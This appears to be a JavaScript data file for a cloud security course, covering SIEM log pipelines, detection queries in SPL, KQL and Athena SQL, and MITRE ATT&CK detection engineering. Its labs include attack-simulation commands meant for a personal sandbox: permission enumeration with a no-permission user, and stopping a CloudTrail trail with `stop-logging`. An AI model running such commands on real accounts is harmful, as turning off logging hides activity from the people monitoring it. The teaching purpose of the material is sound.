// Topic content for Detection, SIEM and response; Multi-cloud: Azure and Google Cloud
Object.assign(window.TOPICS = window.TOPICS || {}, {
  "r-siem": {
    "bg": "A cloud account produces millions of log lines a day across CloudTrail, VPC Flow Logs, GuardDuty, load balancers and applications, and no person can read them one source at a time. Security information and event management (SIEM) tools grew out of two older product types in the early 2000s: security information management (storing and reporting on logs for audits) and security event management (correlating events in real time to raise alerts). Analysts at Gartner joined the two names into SIEM, and regulations such as PCI DSS, which demand that logs be collected, kept and reviewed, made SIEM a standard purchase. In the cloud the hard part is no longer the SIEM screen but the log pipeline behind it: getting the right logs from many accounts into one place, in a shared format, at a cost the company can afford. A cloud security engineer is usually the person who builds and maintains that pipeline, so you must know how it works end to end.",
    "explain": [
      "In the AWS security phase you switched on CloudTrail, Config and VPC Flow Logs (topic s-logging) and saw GuardDuty and Security Hub raise findings (topic s-detect). Those services produce evidence. A SIEM is where that evidence is collected, searched, correlated and turned into alerts that a person in a security operations centre (SOC) works on. In your network operations job you already did the same thing with network alarms in a monitoring tool and tickets in ServiceNow; a SIEM is that idea applied to security events.",
      {"h": "What a log pipeline does"},
      "Every SIEM, whatever the vendor, sits at the end of a pipeline with the same stages:",
      {"ul": [
        "**Collect**: pull or receive logs from each source. In AWS this usually means CloudTrail and Flow Logs written to an S3 bucket in a central log archive account, plus findings sent through EventBridge.",
        "**Parse**: split each raw record into named fields (user, source IP, action, result). CloudTrail is already JSON, which helps; firewall and application logs often need custom parsing.",
        "**Normalise**: rename fields to a common schema so that `sourceIPAddress` from CloudTrail and `srcaddr` from Flow Logs both become one field such as `src_ip`. Without this, every query has to know every source's field names.",
        "**Enrich**: add context, such as the account owner's team, whether an IP belongs to a known VPN, or a threat intelligence reputation score.",
        "**Store**: keep hot, searchable data for weeks and cheaper archived data for months or years, according to your retention policy.",
        "**Detect and alert**: run scheduled searches and correlation rules, and send alerts to a case queue or ticketing tool."
      ]},
      "A common AWS design: CloudTrail organisation trail writes to S3, S3 sends an event notification to an SQS queue, and the SIEM's AWS connector reads the queue to learn which new files to fetch. The queue matters because it lets the SIEM pick up only new files instead of listing the whole bucket again and again. Near-real-time sources such as GuardDuty findings can go through EventBridge to Amazon Data Firehose (formerly Kinesis Data Firehose), which can deliver straight into Splunk, OpenSearch or an HTTP endpoint.",
      {"h": "Schemas and Amazon Security Lake"},
      "Normalisation is where most pipeline work goes. Each vendor has its own common model: the Splunk Common Information Model (CIM), the Elastic Common Schema (ECS), and Microsoft Sentinel's ASIM. The Open Cybersecurity Schema Framework (OCSF), started in 2022 by AWS, Splunk and others, is an open schema meant to be shared across vendors. Amazon Security Lake collects CloudTrail, VPC Flow Logs, Route 53 Resolver query logs, Security Hub findings and other sources from every account and region in an organisation, converts them to OCSF, and stores them as Parquet files (a compressed, column-based file format) in S3 that you own. You then query it with Athena or let a SIEM subscribe to it. The idea is to separate storage, which is cheap in S3, from the analytics engine, which is expensive.",
      {"h": "The tools you will meet"},
      {"ul": [
        "**Splunk** (now owned by Cisco): the most common enterprise SIEM, with its own query language, SPL. Splunk Enterprise Security is its SIEM application.",
        "**Microsoft Sentinel**: a cloud-native SIEM built on Azure Log Analytics, queried with KQL, with connectors for AWS CloudTrail through S3 and SQS.",
        "**Google Security Operations** (formerly called Chronicle): Google's SIEM and SOAR platform, which normalises data into its Unified Data Model (UDM).",
        "**Elastic Security** and **OpenSearch Security Analytics**: search-engine-based options; OpenSearch is the open-source fork of Elasticsearch that AWS offers as a managed service.",
        "**Wazuh**: a free, open-source option popular in labs and small companies.",
        "**AI-era features**: Microsoft Security Copilot, Gemini in Google Security Operations and Splunk's AI assistant can turn a plain-English question into a query or summarise an incident. They speed up analysts but can produce wrong queries, so you must still be able to read and check the query yourself."
      ]},
      {"h": "Example: what a detection looks like at the end of the pipeline"},
      "Once CloudTrail is in the SIEM and normalised, a simple correlation rule might say: alert when the same identity calls `StopLogging` or `DeleteTrail` on CloudTrail, because an attacker who wants to hide often turns logging off first. You will write that rule in three query languages in the next topic.",
      {"code": "{\n  \"eventSource\": \"cloudtrail.amazonaws.com\",\n  \"eventName\": \"StopLogging\",\n  \"userIdentity\": {\"type\": \"AssumedRole\", \"arn\": \"arn:aws:sts::111122223333:assumed-role/dev-admin/priya\"},\n  \"sourceIPAddress\": \"203.0.113.50\",\n  \"awsRegion\": \"ap-south-1\",\n  \"requestParameters\": {\"name\": \"org-trail\"}\n}", "lang": "json"},
      {"h": "Security angle and common mistakes"},
      {"ul": [
        "**Collecting everything without a reason.** Most SIEMs charge by data ingested or stored, so check the current pricing page and start from use cases: which attacks do you need to see, and which logs prove them?",
        "**Silent source failure.** A broken connector looks exactly like a quiet day. Build a health alert that fires when a source sends no data for a set period.",
        "**Logs stored where an attacker can delete them.** Keep the log archive in a separate account, use S3 Object Lock or tight bucket policies, and deny `cloudtrail:StopLogging` with an SCP.",
        "**Time problems.** Store and display everything in UTC, and remember that CloudTrail can deliver events several minutes after they happen, so scheduled searches need a small overlap window.",
        "**Alert fatigue.** Hundreds of low-value alerts a day train analysts to ignore all of them. Tune or remove noisy rules; a smaller set of trusted alerts is better.",
        "**No data owner.** Each source needs someone responsible for keeping it flowing and for changes to its format."
      ]}
    ],
    "terms": [
      ["SIEM", "Security information and event management: a system that collects logs from many sources, stores them, searches them and raises alerts by correlating events."],
      ["SOC", "Security operations centre: the team, often working in shifts, that watches security alerts, investigates them and escalates real incidents."],
      ["Log pipeline", "The chain of steps that moves logs from where they are produced to where they are analysed: collect, parse, normalise, enrich, store and detect."],
      ["Parsing", "Splitting a raw log line into named fields so that each value can be searched and compared."],
      ["Normalisation", "Renaming and reshaping fields from different sources into one common schema so that one query works across all of them."],
      ["Enrichment", "Adding extra context to an event, such as asset owner, geolocation or threat intelligence reputation, at collection or search time."],
      ["Correlation rule", "A detection that links several events, possibly from different sources, to decide that something suspicious has happened."],
      ["OCSF", "Open Cybersecurity Schema Framework: an open, vendor-neutral schema for security events, used by Amazon Security Lake."],
      ["Amazon Security Lake", "An AWS service that gathers security logs from all accounts and regions into an S3-based data lake in OCSF format."],
      ["Parquet", "A compressed, column-based file format that makes analytical queries over large data sets faster and cheaper because only the needed columns are read."],
      ["Amazon Data Firehose", "An AWS service (formerly Kinesis Data Firehose) that streams records to destinations such as S3, OpenSearch, Splunk or an HTTP endpoint."],
      ["SQS", "Amazon Simple Queue Service: a managed message queue. SIEM connectors often read S3 event notifications from SQS to learn which new log files to fetch."],
      ["Retention", "How long logs are kept, usually set by policy or regulation, with recent data kept searchable and older data archived more cheaply."],
      ["Alert fatigue", "The state where analysts receive so many low-value alerts that they start ignoring or rushing through all alerts, including real ones."]
    ],
    "lab": {
      "title": "Ship your own CloudTrail logs into a local Splunk",
      "cost": "Free tier",
      "steps": [
        "Use your personal sandbox AWS account with a budget alarm, never an employer's account. Confirm a CloudTrail trail is writing to an S3 bucket (CloudTrail console, Trails). If not, create one for management events only.",
        "Generate some activity: in the console create and delete an IAM user, start and stop a free-tier EC2 instance, and try `aws s3 ls` with a user that has no S3 permission so you get AccessDenied errors.",
        "Download a day of logs to your laptop: `aws s3 sync s3://YOUR-TRAIL-BUCKET/AWSLogs/YOUR-ACCOUNT-ID/CloudTrail/ap-south-1/2026/12/13/ ./ct-logs/` (change region and date). The files are gzip-compressed JSON.",
        "Install Docker Desktop if you have not already, then run the official `splunk/splunk` image, following its Docker Hub page for the current required environment variables (licence acceptance and an admin password). Splunk Enterprise starts on a trial licence and can be switched to the free licence, which has a daily ingest limit.",
        "Open `http://localhost:8000`, log in, and use Settings, Add Data, Upload to load the files from `ct-logs`, setting sourcetype `_json` and a new index called `aws`.",
        "Search `index=aws | spath | stats count by eventName | sort - count` and look at which API calls are most common in your account.",
        "Search `index=aws errorCode=AccessDenied | table _time eventName userIdentity.arn sourceIPAddress` and find the denied calls you made in step 2.",
        "Write down, for your own notes, which normalisation you would need to join these logs with VPC Flow Logs (for example the different IP field names).",
        "Clean up: stop and remove the container (`docker rm -f` with its name) and terminate any EC2 instance you started."
      ],
      "verify": "Your Splunk search returns your own AccessDenied events with the correct IAM user ARN and the time you triggered them, and the stats table lists eventName counts from your account."
    },
    "resources": [
      {"t": "What is Amazon Security Lake?", "u": "https://docs.aws.amazon.com/security-lake/latest/userguide/what-is-security-lake.html", "k": "Docs", "free": true},
      {"t": "What is Microsoft Sentinel?", "u": "https://learn.microsoft.com/en-us/azure/sentinel/overview", "k": "Docs", "free": true},
      {"t": "Open Cybersecurity Schema Framework (OCSF)", "u": "https://ocsf.io/", "k": "Docs", "free": true},
      {"t": "Splunk free training courses", "u": "https://www.splunk.com/en_us/training/free-courses/overview.html", "k": "Course", "free": true},
      {"t": "SC-200: Configure your Microsoft Sentinel environment", "u": "https://learn.microsoft.com/en-us/training/paths/sc-200-configure-azure-sentinel-environment/", "k": "Course", "free": true},
      {"t": "Google Security Operations", "u": "https://cloud.google.com/security/products/security-operations", "k": "Docs", "free": true},
      {"t": "Security Analytics for Amazon OpenSearch Service", "u": "https://docs.aws.amazon.com/opensearch-service/latest/developerguide/security-analytics.html", "k": "Docs", "free": true}
    ],
    "check": [
      {"q": "Walk me through how CloudTrail logs from 40 AWS accounts end up searchable in a SIEM.", "a": "An organisation trail in the management account writes every account's events to one S3 bucket in a dedicated log archive account. S3 event notifications go to an SQS queue, and the SIEM's AWS connector polls that queue to fetch only the new files. The SIEM parses the JSON, normalises fields to its schema, enriches them (for example with account owner) and indexes them. I would also add a health alert so that a stopped feed is noticed quickly."},
      {"q": "Your SIEM bill doubled this month. What do you look at?", "a": "First I find which source and which event types grew, because ingest volume is usually the driver. Common causes are a new data source turned on without filtering, a noisy service such as VPC Flow Logs at full detail, or a misbehaving application logging in a loop. I then decide what to filter, sample or send only to cheaper storage such as S3 or Security Lake, keeping the events our detections and compliance actually need."},
      {"q": "What is normalisation and why does it matter for detection?", "a": "Normalisation maps fields from different sources into one schema, for example making CloudTrail's sourceIPAddress and Flow Logs' srcaddr both a common src_ip field. Without it, each detection has to know every source's field names, so rules break or miss data when a new source is added. With it, one rule such as 'this IP was seen in both a failed login and a large data transfer' works across sources."},
      {"q": "The SIEM shows no CloudTrail events for the last six hours. Is this good news?", "a": "No, it is more likely a broken pipeline or an attacker who stopped logging. I would check the trail status in CloudTrail, check whether new files are arriving in S3, check the SQS queue and connector errors, and search for StopLogging, DeleteTrail or PutEventSelectors events just before the gap. A source-health alert should have caught this automatically."},
      {"q": "Why might a company use Amazon Security Lake alongside a SIEM instead of sending everything to the SIEM?", "a": "Security Lake keeps a full copy of logs in S3 in the open OCSF format at storage prices, which is cheaper than SIEM ingest for large, rarely searched data such as Flow Logs. The SIEM can then receive only the high-value subsets used for real-time alerting, while investigators query the full lake with Athena when they need history. It also avoids being locked into one vendor's format."}
    ]
  },
  "r-query": {
    "bg": "Every SIEM and log store has a query language, and the analyst who can write a precise query in minutes finds an attacker while others are still scrolling. Splunk created SPL (Search Processing Language) in the 2000s around the Unix idea of piping one command's output into the next. Microsoft built KQL (Kusto Query Language) for its Azure Data Explorer engine, and it is now the language of Microsoft Sentinel, Defender XDR and Log Analytics. SQL, the oldest of the three, is how you query logs stored in S3 through Amazon Athena, CloudTrail Lake and Security Lake. Job adverts for SOC and cloud security roles name these languages directly, and interviewers often ask you to write a query live.",
    "explain": [
      "You met a SIEM pipeline in the previous topic. This topic is about asking questions of the data once it arrives. The three languages look different but think alike: filter the rows you care about, group them, count them, and keep the groups that cross a threshold. If you learn that shape once, you can move between tools quickly.",
      {"h": "SPL: commands joined by pipes"},
      "An SPL search starts with a filter (index, sourcetype and field values) and then passes results through commands separated by the pipe character `|`, just as in a Linux shell. Key commands are `stats` (count and group), `eval` (create a new field), `where` (filter on a computed value), `table` (choose columns), `rex` (extract a field with a regular expression), `bin` (put timestamps into buckets) and `sort`. Field names are case-sensitive. Searching early and narrowly (index and time range first) is what keeps Splunk searches fast.",
      {"h": "KQL: a pipeline over tables"},
      "KQL also uses pipes, but every query starts from a table name, such as `AWSCloudTrail` in Microsoft Sentinel or `SigninLogs` for Microsoft Entra ID sign-ins. Common operators are `where`, `summarize` (like SQL GROUP BY), `extend` (add a column), `project` (choose columns), `join`, `bin()` for time buckets, and functions such as `ago(1d)`, `dcount()` and `make_set()`. Column names in Sentinel's AWS table are PascalCase, for example `UserIdentityArn` and `SourceIpAddress`.",
      {"h": "SQL in Athena: querying files in S3"},
      "Amazon Athena runs SQL (based on the Trino and Presto engines) directly over files in S3. You define a table that describes the file layout, and Athena reads only the files that match your query. Athena charges by the amount of data scanned (check the current pricing page), so you should filter on partition columns such as date and region, and prefer compressed, columnar formats such as Parquet. CloudTrail Lake offers a similar SQL interface over its own managed event store, and Security Lake data is queried through Athena as well.",
      {"h": "One detection in all three languages"},
      "The detection: **one identity receiving many access-denied errors across many different API calls in a short time**. This pattern (ATT&CK technique T1580, Cloud Infrastructure Discovery, among others) often means stolen credentials are being tested to see what they can do, or a tool such as Pacu is enumerating permissions. We count denied calls in 10-minute windows, per identity and source IP, and alert when there are at least 10 denials across at least 5 distinct API names. Note that EC2 reports its error as `Client.UnauthorizedOperation`, which is why each query also matches that suffix.",
      "Splunk, using the Splunk Add-on for AWS sourcetype:",
      {"code": "index=aws sourcetype=\"aws:cloudtrail\" (errorCode=\"AccessDenied\" OR errorCode=\"*UnauthorizedOperation\")\n| bin _time span=10m\n| stats count AS denied dc(eventName) AS distinct_apis values(eventSource) AS services BY _time, userIdentity.arn, sourceIPAddress\n| where denied >= 10 AND distinct_apis >= 5\n| sort - denied", "lang": "spl"},
      "KQL, in Microsoft Sentinel with the AWS S3 connector filling the `AWSCloudTrail` table:",
      {"code": "AWSCloudTrail\n| where TimeGenerated > ago(1d)\n| where ErrorCode == \"AccessDenied\" or ErrorCode endswith \"UnauthorizedOperation\"\n| summarize Denied = count(), DistinctApis = dcount(EventName), Services = make_set(EventSource)\n    by bin(TimeGenerated, 10m), UserIdentityArn, SourceIpAddress\n| where Denied >= 10 and DistinctApis >= 5\n| order by Denied desc", "lang": "kql"},
      "Athena SQL, using the `cloudtrail_logs` table that the CloudTrail console can create for you:",
      {"code": "SELECT\n  from_unixtime(floor(to_unixtime(from_iso8601_timestamp(eventtime)) / 600) * 600) AS window_start,\n  useridentity.arn AS principal,\n  sourceipaddress,\n  count(*) AS denied,\n  count(DISTINCT eventname) AS distinct_apis,\n  array_agg(DISTINCT eventsource) AS services\nFROM cloudtrail_logs\nWHERE (errorcode = 'AccessDenied' OR errorcode LIKE '%UnauthorizedOperation')\n  AND from_iso8601_timestamp(eventtime) > current_timestamp - interval '1' day\nGROUP BY 1, 2, 3\nHAVING count(*) >= 10 AND count(DISTINCT eventname) >= 5\nORDER BY denied DESC;", "lang": "sql"},
      "Read the three side by side. The filter is the first line or the WHERE clause; the 10-minute bucket is `bin` in SPL and KQL and integer division of the Unix time in SQL; the grouping is `stats ... BY`, `summarize ... by` and `GROUP BY`; the threshold is `where` after grouping in SPL and KQL and `HAVING` in SQL. In Athena, if your table is partitioned by date, add a filter on the partition column as well, or the query scans every file in the bucket.",
      {"h": "Translating, AI help and common mistakes"},
      "Sigma, covered in the next topic, lets you write a detection once in YAML and convert it to SPL, KQL and other languages. AI assistants in Sentinel, Google Security Operations and Splunk can draft queries from plain English. Both save time, but you must still read the output, because a converted or generated query can use the wrong field name and silently return nothing.",
      {"ul": [
        "**Wrong time range**: the query runs over the last 15 minutes by default and misses the event. Always set the range on purpose.",
        "**Case and field-name errors**: `ErrorCode` versus `errorCode` versus `errorcode`. A query with a misspelt field returns zero rows, not an error, so test every detection against a known-bad sample.",
        "**Thresholds copied blindly**: 10 denials may be normal for a busy automation role. Check a week of baseline data before setting numbers, and allow-list known noisy identities with a comment explaining why.",
        "**Expensive Athena scans**: no partition filter, `SELECT *` on large tables.",
        "**Not saving queries**: good hunting queries should go into version control and become scheduled detections."
      ]}
    ],
    "terms": [
      ["SPL", "Search Processing Language: Splunk's query language, made of search commands joined by pipes."],
      ["KQL", "Kusto Query Language: Microsoft's read-only query language for Azure Data Explorer, Log Analytics, Microsoft Sentinel and Defender XDR."],
      ["Amazon Athena", "A serverless AWS service that runs SQL queries directly over files stored in S3 and charges by the data scanned."],
      ["CloudTrail Lake", "A managed CloudTrail feature that stores events in its own event data store and lets you query them with SQL, without managing S3 tables."],
      ["Pipe", "The `|` character that passes the output of one command or operator into the next, used in SPL and KQL."],
      ["Aggregation", "Combining many rows into summary rows, such as counting events per user, done with stats, summarize or GROUP BY."],
      ["Time bucketing", "Rounding timestamps down to fixed windows (for example 10 minutes) so that events can be counted per window; `bin` in SPL and KQL."],
      ["Partition", "A way of laying out files in S3 by folder values such as region and date, so that Athena can skip files that do not match the query."],
      ["Distinct count", "The number of different values in a field, such as how many different API names one user called; `dc()`, `dcount()` or `COUNT(DISTINCT)`."],
      ["Threshold", "The number at which a count becomes suspicious enough to alert, chosen after studying normal behaviour."],
      ["Baseline", "A measurement of what normal activity looks like for a user, role or system, used to set thresholds and spot unusual behaviour."],
      ["Trino", "An open-source distributed SQL engine (a fork of Presto) on which current Athena engine versions are based."]
    ],
    "lab": {
      "title": "Detect permission enumeration with Athena",
      "cost": "A few dollars; delete after",
      "steps": [
        "Work only in your personal sandbox AWS account with a budget alarm set. Make sure a CloudTrail trail is delivering to S3.",
        "Create a test IAM user `enum-test` with no policies attached, create an access key for it, and configure it locally: `aws configure --profile enumtest`.",
        "Generate denied calls across several services: run `aws s3 ls`, `aws ec2 describe-instances`, `aws iam list-users`, `aws lambda list-functions`, `aws rds describe-db-instances`, `aws dynamodb list-tables` and `aws kms list-keys`, each with `--profile enumtest`, two or three times each.",
        "Wait 15 minutes for delivery. In the CloudTrail console open Event history and choose Create Athena table, pick your trail bucket, and note the table name (rename it `cloudtrail_logs` if you like).",
        "In the Athena console, set a query result location in an S3 bucket you own, then run the Athena query from this topic. Edit thresholds down (for example 5 and 3) if your test produced fewer calls.",
        "Run `SELECT eventname, errorcode, count(*) FROM cloudtrail_logs WHERE useridentity.username = 'enum-test' GROUP BY 1, 2;` and compare with what you ran.",
        "If you have a Splunk container from the previous lab, upload the same log files and run the SPL version to see that both return the same identity.",
        "Clean up: delete the access key and the `enum-test` user, and delete old Athena query results from the results bucket."
      ],
      "verify": "The Athena query returns one row for the enum-test user with your laptop's public IP, a denied count above your threshold and services including s3, ec2 and iam."
    },
    "resources": [
      {"t": "Querying AWS CloudTrail logs (Amazon Athena User Guide)", "u": "https://docs.aws.amazon.com/athena/latest/ug/cloudtrail-logs.html", "k": "Docs", "free": true},
      {"t": "Kusto Query Language overview", "u": "https://learn.microsoft.com/en-us/kusto/query/", "k": "Docs", "free": true},
      {"t": "Splunk Search Reference", "u": "https://help.splunk.com/en/splunk-enterprise/search/spl-search-reference", "k": "Docs", "free": true},
      {"t": "Working with AWS CloudTrail Lake", "u": "https://docs.aws.amazon.com/awscloudtrail/latest/userguide/cloudtrail-lake.html", "k": "Docs", "free": true},
      {"t": "Splunk Boss of the SOC (BOTS)", "u": "https://bots.splunk.com/", "k": "Lab", "free": true},
      {"t": "Boss of the SOC v3 data set (includes AWS logs)", "u": "https://github.com/splunk/botsv3", "k": "Lab", "free": true},
      {"t": "Microsoft Sentinel GitHub repository (community KQL detections)", "u": "https://github.com/Azure/Azure-Sentinel", "k": "Tool", "free": true}
    ],
    "check": [
      {"q": "Write, in words, the logic of a query that finds a user who logged into the AWS console without MFA.", "a": "Filter CloudTrail for eventName ConsoleLogin with responseElements.ConsoleLogin equal to Success. Then keep rows where additionalEventData.MFAUsed is 'No'. Group by user ARN and source IP to show who and from where, and exclude identities that log in through IAM Identity Center or a federated provider, where MFA is enforced at the identity provider and not visible in this field."},
      {"q": "Your scheduled Athena detection is costing more every month. How do you fix it?", "a": "Check how much data each run scans in the query history. Add filters on partition columns (date, region, account) so only recent files are read, select only needed columns, and consider converting logs to Parquet or using Security Lake, which already stores Parquet. If the detection must be near real time, a streaming approach through EventBridge may be cheaper than repeatedly scanning S3."},
      {"q": "A colleague's KQL detection has never fired in six months. What do you check?", "a": "I would confirm the table still receives data, then check field names and case against a real row, because a misspelt column returns zero results without error. Next I would check that the time range and schedule overlap so events are not missed between runs. Finally, I would replay a known-bad event, for example with an attack simulation in a sandbox, and confirm the rule triggers."},
      {"q": "Explain the difference between `where` before and after `stats` or `summarize`.", "a": "A where clause before aggregation filters raw events, which reduces the data being grouped and is the main way to make a query fast. A where after aggregation filters the summary rows, for example keeping only users with more than 10 failures. In SQL these are WHERE and HAVING respectively."},
      {"q": "Why might the same detection give different results in Splunk and Athena?", "a": "The data may differ: the SIEM might filter some sources at ingest or have a different retention period, and timestamps may be indexed differently (event time versus ingest time). Field extraction can differ too, for example arrays flattened differently. Time-bucket boundaries and time zones can also shift counts between windows."}
    ]
  },
  "r-mitre": {
    "bg": "Defenders used to describe attacks loosely, with words like 'malware' or 'hacking', which made it hard to compare tools or know which attacks a SOC could actually detect. MITRE, a US not-for-profit that runs research centres for the government, began ATT&CK (Adversarial Tactics, Techniques and Common Knowledge) in 2013 while studying how attackers behave after they break into a Windows network, and released it publicly in 2015. It is now a free, shared catalogue of real attacker behaviour, with a matrix for cloud platforms including AWS, Azure, Google Cloud, Microsoft Entra ID and Office suites. Detection engineering is the practice of turning that knowledge into tested, maintained detection rules, handled like software. Interviewers for cloud detection roles expect you to name techniques, map your detections to them and explain how you know a rule works.",
    "explain": [
      "In the previous topic you wrote one query. A real SOC has hundreds, and it needs to know what they cover, what they miss, and whether they still work. ATT&CK gives the shared vocabulary for the first two questions, and detection engineering answers the third.",
      {"h": "How ATT&CK is organised"},
      "ATT&CK has three layers. A **tactic** is the attacker's goal at one stage, the 'why': for example Initial Access, Persistence, Privilege Escalation, Defense Evasion, Credential Access, Discovery, Lateral Movement, Collection, Exfiltration and Impact. A **technique** is how they achieve that goal, and a **sub-technique** is a more specific variant. Each has an ID. Some cloud examples you should know:",
      {"ul": [
        "**T1078.004 Valid Accounts: Cloud Accounts**: logging in with stolen but genuine credentials, the most common way into cloud accounts.",
        "**T1552.005 Unsecured Credentials: Cloud Instance Metadata API**: stealing role credentials from an instance's metadata service, as in the 2019 Capital One breach.",
        "**T1098.001 Account Manipulation: Additional Cloud Credentials**: creating a new access key for an existing user to keep access.",
        "**T1562.008 Impair Defenses: Disable or Modify Cloud Logs**: stopping or deleting a CloudTrail trail.",
        "**T1580 Cloud Infrastructure Discovery**: listing instances, buckets and other resources to map the account.",
        "**T1530 Data from Cloud Storage**: reading data from S3 buckets or similar.",
        "**T1537 Transfer Data to Cloud Account**: sharing a snapshot or copying data to an account the attacker controls."
      ]},
      "Each technique page lists real groups that used it, data sources that can reveal it and suggested mitigations. Groups (named threat actors) and software entries link back to the techniques they use. The ATT&CK Navigator is a free web tool where you colour techniques to show, for example, which ones your detections cover, and save that as a layer file.",
      {"h": "The detection engineering lifecycle"},
      {"ul": [
        "**Pick a target**: choose a technique based on threat intelligence, past incidents or a gap in your Navigator layer.",
        "**Research**: learn exactly which API calls and log fields the technique produces. For T1562.008 in AWS that is CloudTrail `StopLogging`, `DeleteTrail`, `UpdateTrail` and `PutEventSelectors`.",
        "**Write the rule**: in your SIEM's language, or in Sigma so it can be converted to several.",
        "**Test**: trigger the technique safely in a sandbox (next-but-one topic: Stratus Red Team) and confirm the rule fires; also run it against a week of normal data to measure false positives.",
        "**Document**: what the alert means, why it matters, known false positives and the response steps. The Palantir Alerting and Detection Strategy (ADS) framework is a popular template.",
        "**Deploy and maintain**: store rules in Git, review them by pull request, test them in CI, and retire or tune rules that misfire."
      ]},
      "Treating detections like code in this way is called **detection as code**. It gives you history, peer review and automated tests, the same benefits you saw for infrastructure as code with Terraform.",
      {"h": "Example: a Sigma rule"},
      "Sigma is an open, YAML-based format for SIEM rules. Converters (the `sigma-cli` tool, built on the pySigma library) translate it into SPL, KQL, Elastic queries and more.",
      {"code": "title: AWS CloudTrail logging stopped or changed\nstatus: experimental\ndescription: Detects calls that stop, delete or weaken a CloudTrail trail, often done by attackers to hide later activity.\nlogsource:\n  product: aws\n  service: cloudtrail\ndetection:\n  selection:\n    eventSource: cloudtrail.amazonaws.com\n    eventName:\n      - StopLogging\n      - DeleteTrail\n      - UpdateTrail\n      - PutEventSelectors\n  condition: selection\nfalsepositives:\n  - Planned changes by the platform team through Terraform\nlevel: high\ntags:\n  - attack.defense-evasion\n  - attack.t1562.008", "lang": "yaml"},
      "Notice the false-positive note. A good rule says when it will fire on legitimate work and how to tell the difference, for example by checking whether the caller is the Terraform pipeline role.",
      {"h": "Choosing what to detect: the Pyramid of Pain"},
      "David Bianco's Pyramid of Pain ranks indicators by how much it hurts an attacker when you detect them. Hash values and IP addresses are at the bottom: trivial for the attacker to change. Tools and **TTPs** (tactics, techniques and procedures) are at the top: changing how they work is expensive. In the cloud, an alert on 'CloudTrail stopped by any identity' (behaviour) is far more durable than an alert on 'API call from IP 203.0.113.50' (indicator). Aim most of your effort at behaviours.",
      {"h": "Common mistakes"},
      {"ul": [
        "**Coverage theatre**: colouring a technique green in Navigator because one weak rule touches it. Coverage should mean tested, working detection.",
        "**Rules never tested**: a rule with a wrong field name looks fine but never fires. Every rule needs a test case.",
        "**Only using vendor rules**: GuardDuty and Defender are a good base, but your own environment has risks only you know, such as a sensitive bucket or a break-glass role.",
        "**No owner or runbook**: an alert nobody knows how to handle gets closed without investigation.",
        "**Ignoring AI-era techniques**: ATT&CK and its sister project MITRE ATLAS now describe attacks on AI systems, such as abusing model invocation; Stratus Red Team even has a technique that invokes Bedrock models with stolen credentials."
      ]}
    ],
    "terms": [
      ["MITRE ATT&CK", "A free, public knowledge base of real attacker tactics and techniques, organised as matrices for enterprise, cloud, mobile and industrial systems."],
      ["Tactic", "The attacker's goal at a stage of an attack, such as Persistence or Exfiltration."],
      ["Technique", "A specific method used to achieve a tactic, with an ID such as T1530; a sub-technique adds a suffix such as T1078.004."],
      ["TTPs", "Tactics, techniques and procedures: the behaviour pattern of an attacker, harder for them to change than tools or IP addresses."],
      ["ATT&CK Navigator", "A free web tool for colouring and annotating the ATT&CK matrix, often used to show detection coverage."],
      ["Detection engineering", "The discipline of designing, writing, testing, documenting and maintaining detection rules."],
      ["Detection as code", "Managing detection rules in version control with review and automated tests, like application code."],
      ["Sigma", "An open, vendor-neutral YAML format for log-based detection rules that can be converted into many SIEM query languages."],
      ["sigma-cli", "The command-line tool, built on the pySigma library, that converts Sigma rules into a chosen SIEM's query language."],
      ["False positive", "An alert that fires on harmless activity. A false negative is real malicious activity that produces no alert."],
      ["ADS framework", "Palantir's Alerting and Detection Strategy template for documenting a detection: goal, technique, blind spots, false positives, validation and response."],
      ["Pyramid of Pain", "A model by David Bianco ranking indicators from easy for attackers to change (hashes, IPs) to hard (TTPs)."],
      ["Threat intelligence", "Information about attackers, their targets and methods, used to decide what to detect and how to respond."],
      ["MITRE ATLAS", "A sister knowledge base to ATT&CK that catalogues attack techniques against AI and machine learning systems."]
    ],
    "lab": {
      "title": "Map, write and test one cloud detection",
      "cost": "Free tier",
      "steps": [
        "Open the ATT&CK cloud IaaS matrix and read the pages for T1562.008 and T1098.001, noting the data sources each lists.",
        "Open the ATT&CK Navigator, create a new Enterprise layer, filter platforms to IaaS, and colour the techniques that GuardDuty and your own queries from the last topic could detect. Export the layer as JSON to your GitHub repo.",
        "On your laptop, with Python installed, run `pip install sigma-cli`, then `sigma plugin install splunk`.",
        "Save the Sigma rule from this topic as `cloudtrail_stop.yml`, then run `sigma convert -t splunk --without-pipeline cloudtrail_stop.yml` and read the generated SPL.",
        "In your sandbox account only (budget alarm on), create a throwaway trail named `test-trail` writing to a new bucket, then run `aws cloudtrail stop-logging --name test-trail` to trigger the technique on purpose.",
        "After about 15 minutes, confirm the `StopLogging` event in CloudTrail Event history, and run the converted query against your local Splunk or an equivalent Athena query.",
        "Write a short ADS-style document for the rule in your repo: goal, technique ID, data source, false positives, how you tested it, and response steps.",
        "Clean up: delete `test-trail` and its bucket. Do not stop your main trail."
      ],
      "verify": "Your saved Navigator layer shows your coverage, the converted query returns the StopLogging event you caused, and your repo contains the Sigma rule plus its documentation."
    },
    "resources": [
      {"t": "MITRE ATT&CK Cloud Matrix", "u": "https://attack.mitre.org/matrices/enterprise/cloud/", "k": "Docs", "free": true},
      {"t": "T1078.004 Valid Accounts: Cloud Accounts", "u": "https://attack.mitre.org/techniques/T1078/004/", "k": "Docs", "free": true},
      {"t": "ATT&CK Navigator", "u": "https://mitre-attack.github.io/attack-navigator/", "k": "Tool", "free": true},
      {"t": "Sigma rules: the basics", "u": "https://sigmahq.io/docs/basics/rules.html", "k": "Docs", "free": true},
      {"t": "SigmaHQ rule repository", "u": "https://github.com/SigmaHQ/sigma", "k": "Tool", "free": true},
      {"t": "Palantir Alerting and Detection Strategy Framework", "u": "https://github.com/palantir/alerting-detection-strategy-framework", "k": "Article", "free": true},
      {"t": "Splunk Security Content (research.splunk.com)", "u": "https://research.splunk.com/", "k": "Docs", "free": true}
    ],
    "check": [
      {"q": "What is the difference between a tactic and a technique? Give a cloud example of each.", "a": "A tactic is the attacker's goal, such as Defense Evasion. A technique is the method used to reach it, such as T1562.008, disabling or modifying cloud logs by calling StopLogging on a CloudTrail trail. One technique can serve more than one tactic; valid cloud accounts, for example, appear under Initial Access, Persistence, Privilege Escalation and Defense Evasion."},
      {"q": "Your manager asks, 'How much of ATT&CK do we cover?' How do you answer honestly?", "a": "I would show a Navigator layer limited to the platforms we run, where a technique only counts as covered if a deployed rule exists and has been tested against a simulation of that technique. I would separate full, partial and no coverage, and point out that 100 percent is neither possible nor the goal. Then I would rank the gaps by our threat model, for example credential theft and logging tampering before rarer techniques."},
